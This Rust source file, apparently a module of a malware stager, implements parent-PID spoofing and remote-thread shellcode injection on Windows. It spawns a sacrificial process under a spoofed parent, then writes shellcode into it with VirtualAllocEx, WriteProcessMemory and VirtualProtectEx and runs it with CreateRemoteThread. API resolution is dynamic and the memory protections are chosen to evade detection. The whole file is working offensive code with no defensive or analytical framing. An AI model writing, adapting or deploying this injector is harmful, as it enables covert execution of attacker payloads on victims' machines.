// injection.rs
// Spawns a sacrificial process with a spoofed parent PID, then injects
// shellcode via VirtualAllocEx → WriteProcessMemory → VirtualProtect(RX)
// → CreateRemoteThread.
//
// No OEP patching, no SetThreadContext, no thread suspension.
// This is the simplest remote-thread injection paired with PPID spoofing.

use std::ffi::c_void;
use std::ptr::null_mut;

use windows::Win32::System::Threading::{
    PROCESS_INFORMATION, STARTUPINFOEXW, STARTUPINFOW,
    LPPROC_THREAD_ATTRIBUTE_LIST, EXTENDED_STARTUPINFO_PRESENT,
};

use crate::dynload;
use crate::utils::to_wide_null;

const PARENT_PROCESS_ATTR: usize = 0x00020000;
const PROCESS_ALL_ACCESS:  u32   = 0x001FFFFF;
const PAGE_READWRITE:      u32   = 0x04;
const PAGE_EXECUTE_READ:   u32   = 0x20;
const MEM_COMMIT_RESERVE:  u32   = 0x3000;

pub fn inject(parent_pid: u32, shellcode: &[u8]) -> Result<(), String> {
    unsafe {
        // ── Resolve APIs ──────────────────────────────────────────────────────
        let fn_open_process   = dynload::open_process()           .ok_or("OpenProcess")?;
        let fn_close_handle   = dynload::close_handle()           .ok_or("CloseHandle")?;
        let fn_valloc_ex      = dynload::virtual_alloc_ex()       .ok_or("VirtualAllocEx")?;
        let fn_vprotect_ex    = dynload::virtual_protect_ex()     .ok_or("VirtualProtectEx")?;
        let fn_write_mem      = dynload::write_process_memory()   .ok_or("WriteProcessMemory")?;
        let fn_crt            = dynload::create_remote_thread()   .ok_or("CreateRemoteThread")?;
        let fn_init_attr      = dynload::init_proc_thread_attr()  .ok_or("InitializeProcThreadAttributeList")?;
        let fn_update_attr    = dynload::update_proc_thread_attr().ok_or("UpdateProcThreadAttribute")?;
        let fn_delete_attr    = dynload::delete_proc_thread_attr().ok_or("DeleteProcThreadAttributeList")?;
        let fn_create_process = dynload::create_process_w()       .ok_or("CreateProcessW")?;
        let fn_sleep          = dynload::sleep()                  .ok_or("Sleep")?;

        // ── Open spoofed parent ───────────────────────────────────────────────
        let parent_handle = fn_open_process(PROCESS_ALL_ACCESS, 0, parent_pid);
        if parent_handle.is_null() {
            return Err("OpenProcess failed".into());
        }

        // ── Build PROC_THREAD_ATTRIBUTE_LIST with spoofed parent ──────────────
        let mut attr_size: usize = 0;
        fn_init_attr(null_mut(), 1, 0, &mut attr_size);

        let mut attr_buf = vec![0u8; attr_size];
        let attr_list    = attr_buf.as_mut_ptr() as *mut c_void;

        if fn_init_attr(attr_list, 1, 0, &mut attr_size) == 0 {
            let _ = fn_close_handle(parent_handle);
            return Err("InitializeProcThreadAttributeList failed".into());
        }

        if fn_update_attr(
            attr_list, 0, PARENT_PROCESS_ATTR,
            &parent_handle as *const *mut c_void as *const c_void,
            std::mem::size_of::<*mut c_void>(),
            null_mut(), null_mut(),
        ) == 0 {
            fn_delete_attr(attr_list);
            let _ = fn_close_handle(parent_handle);
            return Err("UpdateProcThreadAttribute failed".into());
        }

        // ── Spawn sacrificial process with spoofed parent ─────────────────────
        let mut si_ex: STARTUPINFOEXW = std::mem::zeroed();
        si_ex.StartupInfo.cb  = std::mem::size_of::<STARTUPINFOEXW>() as u32;
        si_ex.lpAttributeList = LPPROC_THREAD_ATTRIBUTE_LIST(attr_list as *mut _);

        let mut pi: PROCESS_INFORMATION = std::mem::zeroed();
        let target_str = unsafe { crate::config::STAGER_CONFIG.inject_target() }.to_owned();
        let mut target_path = to_wide_null(&target_str);

        if fn_create_process(
            null_mut(), target_path.as_mut_ptr(),
            null_mut(), null_mut(), 0,
            EXTENDED_STARTUPINFO_PRESENT.0,
            null_mut(), null_mut(),
            &si_ex as *const STARTUPINFOEXW as *const STARTUPINFOW,
            &mut pi,
        ) == 0 {
            fn_delete_attr(attr_list);
            let _ = fn_close_handle(parent_handle);
            return Err("CreateProcessW failed".into());
        }

        // Allow the target process to finish loading its DLL chain before injecting.
        fn_sleep(500);

        // ── Allocate RW, write shellcode, harden to RX — never RWX ───────────
        let mem = fn_valloc_ex(
            pi.hProcess.0 as *mut c_void, null_mut(),
            shellcode.len(), MEM_COMMIT_RESERVE, PAGE_READWRITE,
        );
        if mem.is_null() {
            fn_delete_attr(attr_list);
            let _ = fn_close_handle(parent_handle);
            let _ = fn_close_handle(pi.hProcess.0 as *mut c_void);
            let _ = fn_close_handle(pi.hThread.0 as *mut c_void);
            return Err("VirtualAllocEx failed".into());
        }

        if fn_write_mem(
            pi.hProcess.0 as *mut c_void, mem,
            shellcode.as_ptr() as *const c_void, shellcode.len(), null_mut(),
        ) == 0 {
            fn_delete_attr(attr_list);
            let _ = fn_close_handle(parent_handle);
            let _ = fn_close_handle(pi.hProcess.0 as *mut c_void);
            let _ = fn_close_handle(pi.hThread.0 as *mut c_void);
            return Err("WriteProcessMemory failed".into());
        }

        let mut old: u32 = 0;
        fn_vprotect_ex(pi.hProcess.0 as *mut c_void, mem, shellcode.len(), PAGE_EXECUTE_READ, &mut old);

        // ── CreateRemoteThread → shellcode ────────────────────────────────────
        let h_thread = fn_crt(
            pi.hProcess.0 as *mut c_void, null_mut(), 0,
            Some(std::mem::transmute(mem)),
            null_mut(), 0, null_mut(),
        );
        if !h_thread.is_null() {
            let _ = fn_close_handle(h_thread);
        }

        // ── Clean up ──────────────────────────────────────────────────────────
        fn_delete_attr(attr_list);
        let _ = fn_close_handle(parent_handle);
        let _ = fn_close_handle(pi.hProcess.0 as *mut c_void);
        let _ = fn_close_handle(pi.hThread.0 as *mut c_void);

        Ok(())
    }
}
